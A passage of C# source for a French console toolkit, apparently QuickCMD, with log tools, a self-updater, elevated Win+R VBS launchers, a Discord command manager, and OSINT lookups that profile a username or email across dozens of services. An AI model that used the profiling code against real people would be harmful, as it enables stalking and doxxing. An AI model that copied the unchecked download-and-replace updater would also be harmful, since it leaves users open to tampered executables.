                    if(logs.Length==0) { Console.WriteLine("  Aucun log."); Any(); continue; }
                    Array.Sort(logs);
                    Console.WriteLine("  Les 10 derniers logs:\n");
                    int count=0;
                    for(int i=logs.Length-1; i>=0 && count<10; i--, count++) {
                        try {
                            string[] content=File.ReadAllLines(logs[i]);
                            Console.WriteLine("  "+Path.GetFileName(logs[i])+":");
                            foreach(string l in content) Console.WriteLine("    "+l);
                        } catch(Exception ex) { Console.WriteLine("  Erreur lecture: "+ex.Message); }
                    }
                    Any();
                }
                else if(s=="3") {
                    Console.Write("  Effacer tous les logs ? (o/N) ");
                    if(Console.ReadLine().ToLower()=="o") {
                        try {
                            foreach(string f in logs) File.Delete(f);
                            Console.WriteLine("  Logs effaces.");
                        } catch(Exception ex) { Console.WriteLine("  Erreur: "+ex.Message); }
                    }
                    Any();
                }
                else if(s=="4") {
                    WriteLog("=== ETAT SYSTEME ===");
                    WriteLog("OS: "+Environment.OSVersion);
                    WriteLog("CPU: "+Environment.ProcessorCount+" coeurs");
                    WriteLog("RAM: "+(Environment.WorkingSet/(1024*1024))+" Mo");
                    WriteLog("Heure: "+DateTime.Now.ToString("HH:mm:ss"));
                    WriteLog("Logged in: "+loggedUser);
                    WriteLog("Theme courant: "+themes[curTheme].N);
                    Console.WriteLine("  Etat systeme enregistre.");
                    Any();
                }
            }
        }

        static void WriteLog(string msg) {
            try {
                if(!Directory.Exists(logDir)) Directory.CreateDirectory(logDir);
                string fname=logDir+"\\log_"+DateTime.Now.ToString("yyyyMMdd")+".log";
                string line="["+DateTime.Now.ToString("HH:mm:ss")+"] "+msg;
                File.AppendAllText(fname,line+Environment.NewLine,Encoding.UTF8);
            } catch {}
        }

        static void RunAutoUpdate() {
            while(true) {
                ApplyTheme(themes[curTheme]); Console.Clear(); DrawTitle("MISES A JOUR AUTOMATIQUES");
                Console.WriteLine("  Version actuelle: v"+currentVersion+"\n");
                Console.WriteLine("  [1] Verifier les mises a jour");
                Console.WriteLine("  [2] Telecharger la derniere version");
                Console.WriteLine("  [3] Configurer l'URL de mise a jour");
                Console.WriteLine("  [0] Retour\n");
                string s=Console.ReadLine();
                if(s=="0") return;
                else if(s=="1") {
                    Console.Write("  Verification...");
                    try {
                        WebClient wc=new WebClient();
                        wc.Headers.Add("User-Agent","QuickCMD");
                        string remote=wc.DownloadString(versionUrl).Trim();
                        Console.WriteLine("\n  Version distante: v"+remote);
                        if(remote==currentVersion) Console.WriteLine("  Vous etes a jour !");
                        else Console.WriteLine("  Nouvelle version disponible ! Utilisez [2] pour telecharger.");
                    } catch(Exception ex) {
                        Console.WriteLine("\n  Impossible de verifier: "+ex.Message);
                        Console.WriteLine("  Verifiez votre connexion Internet.");
                    }
                    Any();
                }
                else if(s=="2") {
                    Console.Write("  Telechargement...");
                    try {
                        WebClient wc=new WebClient();
                        wc.Headers.Add("User-Agent","QuickCMD");
                        string exePath=System.Reflection.Assembly.GetExecutingAssembly().Location;
                        string backup=exePath+".bak";
                        if(File.Exists(backup)) File.Delete(backup);
                        if(File.Exists(exePath)) File.Move(exePath,backup);
                        wc.DownloadFile(autoUpdateUrl,exePath);
                        Console.WriteLine("\n  Mise a jour telechargee !");
                        Console.WriteLine("  Redemarrez QuickCMD pour utiliser la nouvelle version.");
                        Console.WriteLine("  (Ancienne version sauvegardee: "+backup+")");
                    } catch(Exception ex) {
                        Console.WriteLine("\n  Erreur telechargement: "+ex.Message);
                    }
                    Any();
                }
                else if(s=="3") {
                    Console.Write("  Nouvelle URL de version: ");
                    string vu=Console.ReadLine();
                    if(!string.IsNullOrWhiteSpace(vu)) versionUrl=vu;
                    Console.Write("  Nouvelle URL de telechargement: ");
                    string du=Console.ReadLine();
                    if(!string.IsNullOrWhiteSpace(du)) autoUpdateUrl=du;
                    Console.WriteLine("  URLs mises a jour.");
                    Any();
                }
            }
        }

        static void RunCreateLauncher() {
            ApplyTheme(themes[curTheme]); Console.Clear(); DrawTitle("LANCEURS WIN+R");
            string exePath=System.Reflection.Assembly.GetExecutingAssembly().Location;
            string[][] launchers=new string[][] {
                new string[]{"quickcmd_hack","Lance le Faux Hack","/hack"},
                new string[]{"quickcmd_discord","Ouvre Discord RPC","/discord"},
                new string[]{"quickcmd_dino","Lance le jeu Dino","/dino"},
                new string[]{"quickcmd_osint","OSINT Username Search","/osint"},
                new string[]{"quickcmd_matrix","Matrix Rain animation","/matrix"},
                new string[]{"quickcmd_fps","Optimiseur FPS","/fps"},
                new string[]{"quickcmd_clean","Nettoyeur temporaire","/clean"},
                new string[]{"quickcmd_snake","Jeu Snake","/snake"},
                new string[]{"quickcmd_info","Infos PC","/info"},
                new string[]{"quickcmd_quest","Controleur Discord","/quest"}
            };
            int sel=0;
            while(true) {
                ApplyTheme(themes[curTheme]); Console.Clear(); DrawTitle("LANCEURS WIN+R");
                Console.WriteLine("  Creer/supprimer des lanceurs Win+R (10 dispo)\n");
                int pathOk=0;
                try { string p=Environment.GetEnvironmentVariable("Path",EnvironmentVariableTarget.User)??""; if(p.Contains(appDir)) pathOk=1; } catch {}
                if(pathOk==1) Console.ForegroundColor=ConsoleColor.Green; else Console.ForegroundColor=ConsoleColor.Yellow;
                Console.WriteLine("  PATH: "+(pathOk==1?"ACTIF (appDir dans le PATH)":"INACTIF (ajoutez le PATH)"));
                Re(); Console.WriteLine();
                for(int i=0;i<launchers.Length;i++) {
                    string f=appDir+"\\"+launchers[i][0]+".vbs";
                    bool exists=File.Exists(f);
                    Console.Write("     ");
                    if(i==sel) { Acc(); Console.Write(">> "); }
                    else { Console.ForegroundColor=ConsoleColor.DarkGray; Console.Write("   "); }
                    if(exists) { Console.ForegroundColor=ConsoleColor.Green; Console.Write("[OK] "); }
                    else { Console.ForegroundColor=ConsoleColor.Red; Console.Write("[  ] "); }
                    Console.ForegroundColor=themes[curTheme].F; Console.Write(launchers[i][0]+" - "+launchers[i][1]);
                    Re(); Console.WriteLine();
                }
                Console.ForegroundColor=ConsoleColor.DarkGray;
                Console.WriteLine("\n     [Enter] creer/supprimer  [P] Ajouter au PATH  [Escape] retour");
                var k=Console.ReadKey(true);
                if(k.Key==ConsoleKey.UpArrow&&sel>0) sel--;
                else if(k.Key==ConsoleKey.DownArrow&&sel<launchers.Length-1) sel++;
                else if(k.Key==ConsoleKey.Enter) {
                    string bf=appDir+"\\"+launchers[sel][0]+".vbs";
                    if(File.Exists(bf)) {
                        File.Delete(bf);
                        Console.ForegroundColor=ConsoleColor.Green;
                        Console.WriteLine("\n  Lanceur '"+launchers[sel][0]+"' supprime.");
                    } else {
                        try {
                            if(!Directory.Exists(appDir)) Directory.CreateDirectory(appDir);
                            string vbs="CreateObject(\"Shell.Application\").ShellExecute \""+exePath.Replace("\\","\\\\")+"\", \""+launchers[sel][2]+"\", \"\", \"runas\", 0";
                            File.WriteAllText(bf, vbs);
                            Console.ForegroundColor=ConsoleColor.Green;
                            Console.WriteLine("\n  Lanceur '"+launchers[sel][0]+"' cree !");
                        } catch(Exception ex) { Console.ForegroundColor=ConsoleColor.Red; Console.WriteLine("\n  Erreur: "+ex.Message); }
                    }
                    Re(); Any();
                }
                else if(k.Key==ConsoleKey.P) {
                    try {
                        string userPath=Environment.GetEnvironmentVariable("Path",EnvironmentVariableTarget.User)??"";
                        if(userPath.Length>0 && !userPath.EndsWith(";")) userPath+=";";
                        if(!userPath.Contains(appDir)) {
                            Environment.SetEnvironmentVariable("Path", userPath+appDir, EnvironmentVariableTarget.User);
                            string currentPath=Environment.GetEnvironmentVariable("Path",EnvironmentVariableTarget.Process)??"";
                            Environment.SetEnvironmentVariable("Path", currentPath+";"+appDir, EnvironmentVariableTarget.Process);
                            Console.ForegroundColor=ConsoleColor.Green;
                            Console.WriteLine("\n  Repertoire ajoute au PATH utilisateur !");
                        } else {
                            Console.WriteLine("\n  Deja dans le PATH.");
                        }
                    } catch(Exception ex) { Console.ForegroundColor=ConsoleColor.Red; Console.WriteLine("\n  Erreur PATH: "+ex.Message); }
                    Re(); Any();
                }
                else if(k.Key==ConsoleKey.Escape) return;
            }
        }

        static string[] LoadSlashCommands() {
            string f=appDir+"\\slash_cmds.json";
            if(!File.Exists(f)) return new string[0];
            try {
                string all=File.ReadAllText(f,Encoding.UTF8);
                List<string> list=new List<string>();
                int i=0;
                while(true) {
                    int ni=all.IndexOf("\"name\":\"",i); if(ni<0) break;
                    ni+=8; int ne=all.IndexOf('\"',ni); string n=all.Substring(ni,ne-ni);
                    int di=all.IndexOf("\"desc\":\"",ne); if(di<0) break;
                    di+=7; int de=all.IndexOf('\"',di); string d=all.Substring(di,de-di);
                    int ri=all.IndexOf("\"resp\":\"",de); if(ri<0) break;
                    ri+=7; int re=all.IndexOf('\"',ri); string r=all.Substring(ri,re-ri);
                    r=r.Replace("\\n","\n").Replace("\\\"","\"").Replace("\\\\","\\");
                    list.Add(n+"|"+d+"|"+r);
                    i=re+1;
                }
                return list.ToArray();
            } catch { return new string[0]; }
        }

        static void SaveSlashCommands(string[] cmds) {
            try {
                if(!Directory.Exists(appDir)) Directory.CreateDirectory(appDir);
                StringBuilder sb=new StringBuilder();
                sb.Append("[");
                for(int i=0;i<cmds.Length;i++) {
                    string[] p=cmds[i].Split('|');
                    if(p.Length<3) continue;
                    if(i>0) sb.Append(",");
                    sb.Append("{\"name\":\""+p[0]+"\",\"desc\":\""+p[1]+"\",\"resp\":\""+p[2].Replace("\\","\\\\").Replace("\"","\\\"").Replace("\n","\\n")+"\"}");
                }
                sb.Append("]");
                File.WriteAllText(appDir+"\\slash_cmds.json",sb.ToString(),Encoding.UTF8);
            } catch {}
        }

        static void RunSlashManager() {
            while(true) {
                ApplyTheme(themes[curTheme]); Console.Clear(); DrawTitle("COMMANDES SLASH DISCORD");
                string[] cmds=LoadSlashCommands();
                Console.WriteLine("  Commandes slash personnalisees ("+cmds.Length+")\n");
                for(int i=0;i<cmds.Length;i++) {
                    string[] p=cmds[i].Split('|');
                    Console.WriteLine("  ["+(i+1)+"] /"+p[0]+" - "+(p.Length>1?p[1]:"?"));
                }
                Console.WriteLine("\n  [A] Ajouter une commande");
                Console.WriteLine("  [S] Supprimer une commande");
                Console.WriteLine("  [G] Enregistrer GLOBALEMENT (1h propagation)");
                Console.WriteLine("  [I] Enregistrer sur une GUILD (instantanee)");
                Console.WriteLine("  [D] Supprimer TOUTES les commandes enregistrees");
                Console.WriteLine("  [0] Retour\n");
                string c=Console.ReadLine().ToLower();
                if(c=="0") return;
                if(c=="a") {
                    Console.Write("  Nom de la commande (sans /): "); string n=Console.ReadLine().Trim();
                    if(n.Length==0||n.Contains("|")||n.Contains(" ")) { Console.WriteLine("  Invalide."); Any(); continue; }
                    Console.Write("  Description: "); string d=Console.ReadLine().Trim();
                    if(d.Length==0) continue;
                    Console.WriteLine("  Reponse du bot (ligne vide = fin) :");
                    StringBuilder sb=new StringBuilder();
                    while(true) {
                        Console.Write("  > ");
                        string line=Console.ReadLine();
                        if(line.Length==0) break;
                        if(sb.Length>0) sb.Append("\n");
                        sb.Append(line);
                    }
                    string r=sb.ToString();
                    if(r.Length==0) continue;
                    List<string> list=new List<string>(cmds);
                    list.Add(n+"|"+d+"|"+r);
                    SaveSlashCommands(list.ToArray());
                    Console.ForegroundColor=ConsoleColor.Green; Console.WriteLine("  Commande /"+n+" ajoutee ("+r.Replace("\n","\\n")+")."); Re(); Any();
                }
                else if(c=="s") {
                    Console.Write("  Numero a supprimer: "); int idx;
                    if(int.TryParse(Console.ReadLine(),out idx)&&idx>=1&&idx<=cmds.Length) {
                        List<string> list=new List<string>(cmds);
                        string[] p=list[idx-1].Split('|');
                        list.RemoveAt(idx-1);
                        SaveSlashCommands(list.ToArray());
                        Console.WriteLine("  Commande /"+p[0]+" supprimee."); Any();
                    }
                }
                else if(c=="g"||c=="i") {
                    if(cmds.Length==0) { Console.WriteLine("  Aucune commande a enregistrer."); Any(); continue; }
                    if(discordBotToken.Length==0) { Console.WriteLine("  Configure d'abord le bot Discord."); Any(); continue; }
                    bool guildMode=(c=="i");
                    string guildId="";
                    if(guildMode) {
                        Console.Write("  ID du serveur (guild): "); guildId=Console.ReadLine().Trim();
                        if(guildId.Length==0) continue;
                    }
                    Console.Write("  Enregistrement des commandes...\n");
                    try {
                        WebClient wc=new WebClient();
                        wc.Headers["Authorization"]="Bot "+discordBotToken;
                        string appInfo=wc.DownloadString("https://discord.com/api/v10/oauth2/applications/@me");
                        int idi=appInfo.IndexOf("\"id\":\"");
                        if(idi<0) { Console.WriteLine("  Impossible de recuperer l'ID application."); Any(); continue; }
                        idi+=6; int ide=appInfo.IndexOf('\"',idi);
                        string appId=appInfo.Substring(idi,ide-idi);
                        Console.WriteLine("  Application ID: "+appId);

                        string baseUrl="https://discord.com/api/v10/applications/"+appId;
                        if(guildMode) baseUrl+="/guilds/"+guildId;
                        baseUrl+="/commands";

                        foreach(string cmd in cmds) {
                            string[] parts=cmd.Split('|');
                            if(parts.Length<3) continue;
                            string jsonData="{\"name\":\""+parts[0]+"\",\"description\":\""+parts[1]+"\",\"type\":1}";
                            wc.Headers["Content-Type"]="application/json";
                            try {
                                string resp=wc.UploadString(baseUrl,"POST",jsonData);
                                if(resp.Contains("\"id\"")) Console.WriteLine("  [OK] /"+parts[0]+" ("+(guildMode?"guild":"global")+")");
                                else Console.WriteLine("  [ERR] /"+parts[0]+": "+resp);
                            } catch(WebException wex) {
                                string err="";
                                try { using(StreamReader sr=new StreamReader(wex.Response.GetResponseStream())) { err=sr.ReadToEnd(); } } catch {}
                                Console.WriteLine("  [ERR] /"+parts[0]+": "+(err.Length>0?err:wex.Message));
                            }
                            Thread.Sleep(500);
                        }
                        Console.WriteLine("  Enregistrement termine.");
                    } catch(Exception ex) { Console.WriteLine("  Erreur: "+ex.Message); }
                    Any();
                }
                else if(c=="d") {
                    if(discordBotToken.Length==0) { Console.WriteLine("  Configure d'abord le bot Discord."); Any(); continue; }
                    Console.Write("  Supprimer TOUTES les commandes enregistrees ? (o/N): ");
                    if(Console.ReadLine().ToLower()!="o") continue;
                    try {
                        WebClient wc=new WebClient();
                        wc.Headers["Authorization"]="Bot "+discordBotToken;
                        string appInfo=wc.DownloadString("https://discord.com/api/v10/oauth2/applications/@me");
                        int idi=appInfo.IndexOf("\"id\":\"");
                        if(idi<0) continue; idi+=6; int ide=appInfo.IndexOf('\"',idi);
                        string appId=appInfo.Substring(idi,ide-idi);
                        string listJson=wc.DownloadString("https://discord.com/api/v10/applications/"+appId+"/commands");
                        int ci=0; int del=0;
                        while(true) {
                            int idi2=listJson.IndexOf("\"id\":\"",ci); if(idi2<0) break;
                            idi2+=6; int ide2=listJson.IndexOf('\"',idi2);
                            string cid=listJson.Substring(idi2,ide2-idi2);
                            try {
                                wc.Headers["Content-Type"]="application/json";
                                HttpWebRequest delReq=(HttpWebRequest)WebRequest.Create("https://discord.com/api/v10/applications/"+appId+"/commands/"+cid);
                                delReq.Method="DELETE";
                                delReq.Headers["Authorization"]="Bot "+discordBotToken;
                                delReq.GetResponse().Close();
                                del++;
                            } catch {}
                            ci=ide2+1;
                        }
                        Console.WriteLine("  "+del+" commandes globales supprimees.");
                    } catch(Exception ex) { Console.WriteLine("  Erreur: "+ex.Message); }
                    Any();
                }
            }
        }

        static void DiscordRPCKeepAlive(System.IO.Pipes.NamedPipeClientStream pipe) {
            try {
                byte[] hdr=new byte[8];
                while(discordRunning && pipe.IsConnected) {
                    try {
                        int read=pipe.Read(hdr,0,8);
                        if(read<8) break;
                        int op=BitConverter.ToInt32(hdr,0);
                        int len=BitConverter.ToInt32(hdr,4);
                        if(len>0 && len<16384) {
                            byte[] data=new byte[len];
                            pipe.Read(data,0,len);
                            string payload=Encoding.UTF8.GetString(data);
                            if(op==3) { // Ping - repondre Pong (opcode 4)
                                byte[] pong=new byte[8+len];
                                BitConverter.GetBytes(4).CopyTo(pong,0); // Pong
                                BitConverter.GetBytes(len).CopyTo(pong,4);
                                Array.Copy(data,0,pong,8,len);
                                pipe.Write(pong,0,pong.Length);
                            } else if(op==2 && payload.Contains("ACTIVITY_UPDATE")) {
                                // Activity mis a jour, tout va bien
                            }
                        }
                    } catch {
                        break;
                    }
                }
            } catch {}
            finally {
                try { pipe.Close(); } catch {}
                discordRunning=false;
                discordRunning=false;
                WriteLog("Discord RPC deconnecte");
            }
        }

        //  OSINT Helpers
        static void LogOSINT(string tool, string target, string summary) {
            try { File.AppendAllText(appDir+"\\osint_history.txt",DateTime.Now.ToString("yyyy-MM-dd HH:mm:ss")+" | "+tool+" | "+target+" | "+summary+"\n"); } catch {}
        }
        static void OSINTSave(string content, string fname) {
            Console.Write("\n  [S] Sauvegarder  [Enter] Ignorer  > ");
            if(Console.ReadLine().ToLower()=="s") {
                string dir=appDir+"\\reports";
                Directory.CreateDirectory(dir);
                string path=dir+"\\"+fname+"_"+DateTime.Now.ToString("yyyyMMdd_HHmmss")+".txt";
                File.WriteAllText(path,content);
                Console.Write("  Sauvegarde: "); Console.ForegroundColor=ConsoleColor.Cyan; Console.WriteLine(path); Re();
            }
        }
        static string StripHtml(string s) {
            string r=""; bool inTag=false;
            for(int i=0;i<s.Length;i++) {
                if(s[i]=='<') inTag=true;
                else if(s[i]=='>') inTag=false;
                else if(!inTag) r+=s[i];
            }
            return r.Trim();
        }
        // ================================================================
        //  OSINT / RENSEIGNEMENT
        // ================================================================
        static void MenuOSINT() {
            string[] items={"Username Search (45 plateformes)","Email Intelligence","Domain / DNS Lookup","IP Intelligence","Web Fingerprinting","Subdomain Enumeration","HaveIBeenPwned","Wayback Machine","Google Dorks","Metadata Viewer","Email Account Finder","Full OSINT Report"};
            while(true) {
                int sel=MenuSelect("OSINT / RENSEIGNEMENT",items);
                if(sel<0) return;
                if(sel==0)RunOSINTUsername(); else if(sel==1)RunOSINTEmail(); else if(sel==2)RunOSINTDomain(); else if(sel==3)RunOSINTIP(); else if(sel==4)RunOSINTWeb();
                else if(sel==5)RunOSINTSubdomain(); else if(sel==6)RunOSINTPwned(); else if(sel==7)RunOSINTWayback(); else if(sel==8)RunOSINTDorks(); else if(sel==9)RunOSINTMetadata();
                else if(sel==10)RunOSINTEmailFinder(); else if(sel==11)RunOSINTFull();
            }
        }

        static void RunOSINTUsername() {
            string build="";
            ApplyTheme(themes[curTheme]); Console.Clear(); DrawTitle("USERNAME SEARCH");
            Acc(); Console.Write("  Username: "); Re();
            string user=Console.ReadLine();
            if(string.IsNullOrWhiteSpace(user)) return;
            string[] names={"GitHub","Twitter/X","Reddit","Instagram","YouTube","Twitch","Pinterest","Telegram","Steam","Medium","Dev.to","Pastebin","GitLab","TryHackMe","Keybase","Replit","Behance","Dribbble","Flickr","Snapchat","TikTok","SoundCloud","HackerNews","Roblox","About.me","Canva","Gravatar","WordPress.com","OpenStreetMap","Hack The Box","Facebook","LinkedIn","Patreon","VK","Chess.com","Spotify","Codepen","Issuu","Imgur","Dailymotion","AngelList","ProductHunt","BuyMeACoffee","Mastodon","Matrix"};
            string[] urls={"https://github.com/"+user,"https://twitter.com/"+user,"https://reddit.com/u/"+user,"https://instagram.com/"+user,"https://youtube.com/@"+user,"https://twitch.tv/"+user,"https://pinterest.com/"+user,"https://t.me/"+user,"https://steamcommunity.com/id/"+user,"https://medium.com/@"+user,"https://dev.to/"+user,"https://pastebin.com/u/"+user,"https://gitlab.com/"+user,"https://tryhackme.com/p/"+user,"https://keybase.io/"+user,"https://replit.com/@"+user,"https://behance.net/"+user,"https://dribbble.com/"+user,"https://flickr.com/people/"+user,"https://snapchat.com/add/"+user,"https://tiktok.com/@"+user,"https://soundcloud.com/"+user,"https://news.ycombinator.com/user?id="+user,"https://www.roblox.com/user.aspx?username="+user,"https://about.me/"+user,"https://canva.com/"+user,"https://gravatar.com/"+user,"https://"+user+".wordpress.com","https://openstreetmap.org/user/"+user,"https://app.hackthebox.com/profile/"+user,"https://facebook.com/"+user,"https://linkedin.com/in/"+user,"https://patreon.com/"+user,"https://vk.com/"+user,"https://chess.com/member/"+user,"https://open.spotify.com/user/"+user,"https://codepen.io/"+user,"https://issuu.com/"+user,"https://imgur.com/user/"+user,"https://dailymotion.com/"+user,"https://angel.co/u/"+user,"https://producthunt.com/@"+user,"https://buymeacoffee.com/"+user,"https://mastodon.social/@"+user,"https://matrix.to/#/@"+user+":matrix.org"};
            int n=names.Length; int[] codes=new int[n]; string[] infos=new string[n]; bool[] done=new bool[n];
            for(int i=0;i<n;i++) codes[i]=-1;
            Console.WriteLine("\n  Scan de "+n+" plateformes en cours...\n");
            Task[] tasks=new Task[n];
            for(int i=0;i<n;i++) {
                int idx=i;
                tasks[idx]=Task.Factory.StartNew(() => {
                    try {
                        HttpWebRequest req=(HttpWebRequest)WebRequest.Create(urls[idx]);
                        req.Method="GET"; req.Timeout=10000; req.UserAgent="QuickCMD/7.0"; req.AllowAutoRedirect=false;
                        using(HttpWebResponse resp=(HttpWebResponse)req.GetResponse()) {
                            codes[idx]=(int)resp.StatusCode;
                            if(codes[idx]==200) infos[idx]="TROUVE"; else if(codes[idx]==404) infos[idx]="INTROUVABLE"; else infos[idx]="Code "+codes[idx];
                        }
                    } catch(WebException wex) {
                        if(wex.Response!=null) {
                            int c=(int)((HttpWebResponse)wex.Response).StatusCode; codes[idx]=c;
                            if(c==404) infos[idx]="INTROUVABLE"; else infos[idx]="Code "+c;
                        } else if(wex.Status==WebExceptionStatus.Timeout) { codes[idx]=-2; infos[idx]="TIMEOUT"; }
                        else if(wex.Status==WebExceptionStatus.NameResolutionFailure) { codes[idx]=-4; infos[idx]="DNS FAIL"; }
                        else { codes[idx]=-3; infos[idx]="ERREUR"; }
                    } catch { codes[idx]=-3; infos[idx]="ERREUR"; }
                    finally { done[idx]=true; }
                });
            }
            int lastD=0;
            while(lastD<n) {
                int d=0; for(int i=0;i<n;i++) if(done[i]) d++;
                if(d!=lastD) { Console.SetCursorPosition(0,Console.CursorTop-1); Console.WriteLine("  "+d+"/"+n+" plateformes verifiees...   "); lastD=d; }
                Thread.Sleep(100);
            }
            Task.WaitAll(tasks);
            Console.Clear(); DrawTitle("RESULTATS - '"+user+"'"); Console.WriteLine();
            int found=0,nf=0,unk=0;
            for(int i=0;i<n;i++) if(codes[i]==200) found++;
            for(int i=0;i<n;i++) if(codes[i]==404) nf++;
            unk=n-found-nf;
            Console.WriteLine("  Trouve: "+found+" | Introuvable: "+nf+" | Incertain: "+unk+"\n");
            Console.ForegroundColor=ConsoleColor.Green; Console.WriteLine("  === TROUVE ("+found+") ==="); Re();
            for(int i=0;i<n;i++) {
                if(codes[i]==200) { build+="[TROUVE] "+names[i]+" "+urls[i]+"\n"; Console.Write("  ["+names[i]+"] "); Console.ForegroundColor=ConsoleColor.Green; Console.Write("TROUVE"); Re(); Console.WriteLine("  "+urls[i]); }
            }
            Console.ForegroundColor=ConsoleColor.DarkGray; Console.WriteLine("\n  === INTROUVABLE ("+nf+") ==="); Re();
            for(int i=0;i<n;i++) { if(codes[i]==404) { Console.Write("  ["+names[i]+"] "); Console.ForegroundColor=ConsoleColor.DarkGray; Console.WriteLine("INTROUVABLE"); Re(); } }
            if(unk>0) { Console.ForegroundColor=ConsoleColor.Yellow; Console.WriteLine("\n  === INCERTAIN ("+unk+") ==="); Re();
                for(int i=0;i<n;i++) { if(codes[i]!=200&&codes[i]!=404&&codes[i]!=-1) { Console.Write("  ["+names[i]+"] "); Console.ForegroundColor=ConsoleColor.Yellow; Console.WriteLine(infos[i]); Re(); } } }
            Re(); Console.WriteLine("\n  URLs valides: copiez-les dans votre navigateur.");
            LogOSINT("Username Search",user,found+" trouve / "+nf+" introuvable / "+unk+" incertain");
            OSINTSave("Username Search: "+user+"\n"+new string('=',50)+"\n"+build,"username_"+user);
            Any();
        }

        static void RunOSINTEmail() {
            ApplyTheme(themes[curTheme]); Console.Clear(); DrawTitle("EMAIL INTELLIGENCE");
            Acc(); Console.Write("  Email: "); Re();
            string email=Console.ReadLine();
            if(string.IsNullOrWhiteSpace(email)||!email.Contains("@")) { Console.WriteLine("  Email invalide."); Any(); return; }
            string domain=email.Split('@')[1];
            // Gravatar
            using(System.Security.Cryptography.MD5 md5=System.Security.Cryptography.MD5.Create()) {
                byte[] hash=md5.ComputeHash(Encoding.UTF8.GetBytes(email.Trim().ToLower()));
                StringBuilder sb=new StringBuilder();
                for(int i=0;i<hash.Length;i++) sb.Append(hash[i].ToString("x2"));
                string hashStr=sb.ToString();
                Console.Write("\n  Gravatar: ");
                try {
                    HttpWebRequest gr=(HttpWebRequest)WebRequest.Create("https://gravatar.com/avatar/"+hashStr+"?d=404&s=1");
                    gr.Method="GET"; gr.Timeout=5000; gr.UserAgent="QuickCMD/6.0";
                    using(HttpWebResponse gresp=(HttpWebResponse)gr.GetResponse()) {
                        if((int)gresp.StatusCode==200) { Console.ForegroundColor=ConsoleColor.Green; Console.WriteLine("PROFIL TROUVE"); Re(); Console.WriteLine("  https://gravatar.com/"+hashStr); }
                        else { Console.ForegroundColor=ConsoleColor.DarkGray; Console.WriteLine("Aucun profil"); Re(); }
                    }
                } catch { Console.ForegroundColor=ConsoleColor.DarkGray; Console.WriteLine("Aucun profil"); Re(); }
            }
            // DNS MX
            Console.Write("\n  Serveurs MX de "+domain+":\n");
            string mx=RunNslookup("MX",domain);
            string[] mxLines=mx.Split(new char[]{'\n','\r'},StringSplitOptions.RemoveEmptyEntries);
            bool mxFound=false;
            foreach(string ml in mxLines) {
                if(ml.Contains("mail exchanger")) { mxFound=true; Console.WriteLine("    "+ml.Trim()); }
            }
            if(!mxFound) Console.WriteLine("    Aucun serveur MX trouve.");
            // Domain age / creation
            Console.Write("\n  WHOIS (domaine):\n");
            string whois=RunNslookup("-type=SOA",domain);
            string[] soaLines=whois.Split(new char[]{'\n','\r'},StringSplitOptions.RemoveEmptyEntries);
            bool soaFound=false;
            foreach(string sl in soaLines) {
                if(sl.Contains("primary name server")||sl.Contains("responsible mail addr")||sl.Contains("serial number")) { soaFound=true; Console.WriteLine("    "+sl.Trim()); }
            }
            if(!soaFound) Console.WriteLine("    Informations SOA indisponibles.");
            // Breach check (simple)
            Console.Write("\n  Verification de securite:\n");
            try {
                HttpWebRequest hbr=(HttpWebRequest)WebRequest.Create("https://haveibeenpwned.com/domain/"+domain);
                hbr.Method="GET"; hbr.Timeout=8000; hbr.UserAgent="QuickCMD/6.0"; hbr.AllowAutoRedirect=false;
                using(HttpWebResponse hbresp=(HttpWebResponse)hbr.GetResponse()) {
                    int hc=(int)hbresp.StatusCode;
                    if(hc==200) { Console.ForegroundColor=ConsoleColor.Yellow; Console.WriteLine("    Domaine reference sur HaveIBeenPwned"); Re(); }
                    else Console.WriteLine("    Aucune information publique.");
                }
            } catch { Console.WriteLine("    Verification indisponible."); }
            LogOSINT("Email Intelligence",email,"Gravatar + MX + WHOIS");
            Re(); Any();
        }

        static void RunOSINTEmailFinder() {
            ApplyTheme(themes[curTheme]); Console.Clear(); DrawTitle("EMAIL ACCOUNT FINDER");
            Acc(); Console.Write("  Email: "); Re();
            string email=Console.ReadLine().Trim().ToLower();
            if(string.IsNullOrWhiteSpace(email)||!email.Contains("@")) { Console.WriteLine("  Email invalide."); Any(); return; }
            string domain=email.Split('@')[1];
            string build="Email: "+email+"\n"+new string('=',50)+"\n";
            Console.WriteLine("\n  Recherche des comptes associes a "+email+"...\n");
            int found=0;
            // Gravatar
            Console.Write("  [Gravatar] ");
            try {
                using(System.Security.Cryptography.MD5 md5=System.Security.Cryptography.MD5.Create()) {
                    byte[] hash=md5.ComputeHash(Encoding.UTF8.GetBytes(email));
                    StringBuilder sb=new StringBuilder();
                    for(int i=0;i<hash.Length;i++) sb.Append(hash[i].ToString("x2"));
                    string hashStr=sb.ToString();
                    HttpWebRequest gr=(HttpWebRequest)WebRequest.Create("https://gravatar.com/avatar/"+hashStr+"?d=404");
                    gr.Method="HEAD"; gr.Timeout=5000; gr.UserAgent="QuickCMD/7.0";
                    using(HttpWebResponse gresp=(HttpWebResponse)gr.GetResponse()) {
                        if((int)gresp.StatusCode==200) {
                            Console.ForegroundColor=ConsoleColor.Green; Console.WriteLine("PROFIL TROUVE"); Re();
                            Console.WriteLine("    https://gravatar.com/"+hashStr);
                            build+="[Gravatar] https://gravatar.com/"+hashStr+"\n"; found++;
                        } else { Console.ForegroundColor=ConsoleColor.DarkGray; Console.WriteLine("Aucun"); Re(); }
                    }
                }
            } catch { Console.ForegroundColor=ConsoleColor.DarkGray; Console.WriteLine("Aucun"); Re(); }
            // emailrep.io
            Console.Write("  [emailrep.io] ");
            try {
                HttpWebRequest er=(HttpWebRequest)WebRequest.Create("https://emailrep.io/"+Uri.EscapeDataString(email));
                er.Method="GET"; er.Timeout=10000; er.UserAgent="QuickCMD/7.0"; er.Headers.Add("Accept","application/json");
                using(HttpWebResponse eresp=(HttpWebResponse)er.GetResponse()) {
                    using(StreamReader sr=new StreamReader(eresp.GetResponseStream())) {
                        string json=sr.ReadToEnd();
                        bool suspicious=json.Contains("\"suspicious\":true");
                        bool spam=json.Contains("\"spam\":true");
                        bool details=json.Contains("\"details\":{");
                        Console.ForegroundColor=suspicious?ConsoleColor.Yellow:ConsoleColor.Green;
                        Console.WriteLine("OK"+(suspicious?" (suspect)":""));
                        Re();
                        if(spam) Console.WriteLine("    Spam: OUI");
                        int profiles=0;
                        string[] svcs={"twitter","github","facebook","linkedin","instagram","snapchat","reddit","tumblr","youtube","pinterest","flickr","steam","patreon","venmo","strava","discord","telegram","whatsapp","signal","wechat","tiktok","twitch","onlyfans","hackernews","producthunt","keybase","medium","devto","behance","dribbble","codepen","replit","gitlab","bitbucket","aboutme","canva","spotify","chess","mastodon","matrix"};
                        foreach(string s in svcs) {
                            if(json.Contains("\""+s+"\"")) profiles++;
                        }
